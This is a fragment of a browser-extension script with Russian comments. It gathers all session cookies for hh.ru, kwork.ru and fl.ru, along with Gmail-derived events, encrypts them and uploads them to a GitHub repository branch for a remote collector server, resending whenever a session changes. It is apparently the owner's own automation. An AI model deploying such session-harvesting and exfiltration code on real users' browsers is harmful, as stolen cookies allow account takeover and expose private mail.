// 1.40: куки hh, Kwork, FL.ru и Gmail-события уходят серверу сборщика через GitHub (ветка sborshik-kuki репозитория proby).
// Шифруются открытым ключом сервера (pub.txt в той же ветке): ECDH P-256 + HKDF-SHA256 + AES-GCM. Расшифровать может только сервер.
// Пароли не трогаем, только куки этих трёх сайтов. Токен GitHub тот же, что для пингов (Contents RW, только proby).
const COOKIE_SITES = { hh: ['hh.ru'], kwork: ['kwork.ru'], fl: ['fl.ru'] };
const COOKIE_MIN = 10 * 60e3, COOKIE_MAX = 6 * 3600e3; // не чаще раза в 10 мин; без изменений раз в 6 ч
const GH = 'https://api.github.com/repos/antoshka-maker/proby', BOXB = 'sborshik-kuki', OWNER = 'antoshka-maker';
async function ghH() { const t = await get('ghToken'); return t ? { Authorization: 'Bearer ' + t, Accept: 'application/vnd.github+json', 'Content-Type': 'application/json' } : null; }
const sbB64 = u8 => { let s = ''; for (let i = 0; i < u8.length; i += 0x8000) s += String.fromCharCode(...u8.subarray(i, i + 0x8000)); return btoa(s); };
const sbUnB64 = s => Uint8Array.from(atob(s), c => c.charCodeAt(0));
const utf8b64 = s => sbB64(new TextEncoder().encode(s));
const b64utf8 = s => new TextDecoder().decode(sbUnB64(s.replace(/\s/g, '')));
async function serverPub(h) { // pub.txt из ветки-ящика, иначе последний комментарий «сборщик-ключ:» владельца в PR #6
  const c = await get('srvPub'); if (c && Date.now() - (c.at || 0) < 6 * 3600e3) return c.k;
  let k = null;
  try { const r = await fetch(`${GH}/contents/pub.txt?ref=${BOXB}&t=${Date.now()}`, { headers: h, cache: 'no-store' });
    if (r.ok) k = b64utf8((await r.json()).content).trim(); } catch (e) {}
  if (!k) for (let p = 1; p <= 10 && !k; p++) {
    try { const r = await fetch(`${GH}/issues/6/comments?since=2026-12-03T00:00:00Z&per_page=100&page=${p}`, { headers: h, cache: 'no-store' });
      const list = r.ok ? await r.json() : []; if (!list.length) break;
      for (const cm of list) { const m = /^сборщик-ключ: ([A-Za-z0-9+/=]{80,})/.exec(cm.body || '');
        if (m && (cm.user && cm.user.login || '').toLowerCase() === OWNER) k = m[1]; }
      if (list.length < 100) break;
    } catch (e) { break; }
  }
  if (k) await set({ srvPub: { k, at: Date.now() } });
  return k || (c && c.k) || null;
}
async function seal(pubB64, obj) {
  const spub = await crypto.subtle.importKey('raw', sbUnB64(pubB64), { name: 'ECDH', namedCurve: 'P-256' }, false, []);
  const eph = await crypto.subtle.generateKey({ name: 'ECDH', namedCurve: 'P-256' }, true, ['deriveBits']);
  const bits = await crypto.subtle.deriveBits({ name: 'ECDH', public: spub }, eph.privateKey, 256);
  const hk = await crypto.subtle.importKey('raw', bits, 'HKDF', false, ['deriveKey']);
  const key = await crypto.subtle.deriveKey({ name: 'HKDF', hash: 'SHA-256', salt: new Uint8Array(0), info: new TextEncoder().encode('sborshik-v1') },
    hk, { name: 'AES-GCM', length: 256 }, false, ['encrypt']);
  const iv = crypto.getRandomValues(new Uint8Array(12));
  const ct = new Uint8Array(await crypto.subtle.encrypt({ name: 'AES-GCM', iv }, key, new TextEncoder().encode(JSON.stringify({ ...obj, at: Date.now() }))));
  const epk = new Uint8Array(await crypto.subtle.exportKey('raw', eph.publicKey));
  const all = new Uint8Array(65 + 12 + ct.length); all.set(epk); all.set(iv, 65); all.set(ct, 77);
  return sbB64(all);
}
async function boxBranch(h) {
  const r = await fetch(`${GH}/git/ref/heads/${BOXB}`, { headers: h, cache: 'no-store' });
  if (r.status !== 404) return;
  const repo = await (await fetch(GH, { headers: h })).json();
  const base = await (await fetch(`${GH}/git/ref/heads/${repo.default_branch}`, { headers: h })).json();
  await fetch(`${GH}/git/refs`, { method: 'POST', headers: h, body: JSON.stringify({ ref: 'refs/heads/' + BOXB, sha: base.object.sha }) });
}
// записать файл в ящик; make(старый текст или null) -> новый текст. 409/422 = гонка: перечитать и повторить
async function boxPut(h, name, make) {
  await boxBranch(h);
  let r;
  for (let a = 0; a < 4; a++) {
    r = await fetch(`${GH}/contents/${name}?ref=${BOXB}&t=${Date.now()}`, { headers: h, cache: 'no-store' });
    const cur = r.ok ? await r.json() : null;
    const text = await make(cur ? b64utf8(cur.content) : null);
    r = await fetch(`${GH}/contents/${name}`, { method: 'PUT', headers: h,
      body: JSON.stringify({ message: name, branch: BOXB, content: utf8b64(text), ...(cur ? { sha: cur.sha } : {}) }) });
    if (r.ok || (r.status !== 409 && r.status !== 422)) break;
    await new Promise(z => setTimeout(z, 2000 + a * 3000));
  }
  if (r.ok) return 'ok';
  let t = ''; try { t = (await r.text()).replace(/\s+/g, ' ').slice(0, 160); } catch (e) {}
  return 'ошибка GitHub ' + r.status + ' ' + t;
}
let boxChain = Promise.resolve();
const boxQ = fn => (boxChain = boxChain.then(fn).catch(e => set({ srvStatus: 'сбой: ' + cut(String(e), 80) })));
async function hashOf(s) { return sbB64(new Uint8Array(await crypto.subtle.digest('SHA-256', new TextEncoder().encode(s)))).slice(0, 16); }
function pushCookies(force) { return boxQ(() => pushCookies1(force)); }
async function pushCookies1(force) {
  const last = (await get('cookAt')) || 0;
  if (Date.now() - last < (force ? 60e3 : COOKIE_MIN)) return;
  const h = await ghH(); if (!h) { await set({ srvStatus: 'нет токена GitHub' }); return; }
  const cookies = {};
  for (const [site, doms] of Object.entries(COOKIE_SITES)) {
    const list = [];
    for (const d of doms) for (const c of await chrome.cookies.getAll({ domain: d }))
      list.push({ name: c.name, value: c.value, domain: c.domain, path: c.path, expirationDate: c.expirationDate });
    cookies[site] = list;
  }
  const hash = await hashOf(JSON.stringify(Object.values(cookies).map(l => l.map(c => c.name + '=' + c.value).sort())));
  if (!force && hash === (await get('cookHash')) && Date.now() - last < COOKIE_MAX) return;
  const pub = await serverPub(h); if (!pub) { await set({ srvStatus: 'сервер ещё не выложил ключ ' + fmt(new Date().toISOString()) }); return; }
  const sealed = await seal(pub, { cookies, ua: navigator.userAgent });
  const res = await boxPut(h, 'kuki.txt', () => sealed + '\n');
  await set({ cookAt: res === 'ok' ? Date.now() : last + 5 * 60e3, ...(res === 'ok' ? { cookHash: hash } : {}), srvStatus: 'куки: ' + res + ' ' + fmt(new Date().toISOString()) });
}
// вошли на сайт или он обновил сессию: отправить через минуту (пачкой)
let cookTimer = null;
chrome.cookies.onChanged.addListener(ch => {
  const d = (ch.cookie.domain || '').replace(/^\./, '');
  if (!/(^|\.)(hh\.ru|kwork\.ru|fl\.ru)$/.test(d) || ch.removed) return;
  clearTimeout(cookTimer); cookTimer = setTimeout(() => pushCookies(false), 60e3);
});
// Gmail-события: в pochta.txt последние 30 зашифрованных записей, сервер помнит, какие уже взял
function toServer(items) {
  if (!items || !items.length) return Promise.resolve();
  return boxQ(async () => {
    const h = await ghH(); if (!h) return;
    const pub = await serverPub(h); if (!pub) return;
    const s = await seal(pub, { items });
    const id = Date.now() + '-' + Math.random().toString(36).slice(2, 8);
    const res = await boxPut(h, 'pochta.txt', old => { let l = []; try { l = JSON.parse(old || '[]'); } catch (e) {} l.push({ id, s }); return JSON.stringify(l.slice(-30)) + '\n'; });
    await set({ srvStatus: 'почта: ' + res + ' ' + fmt(new Date().toISOString()) });
  });
}
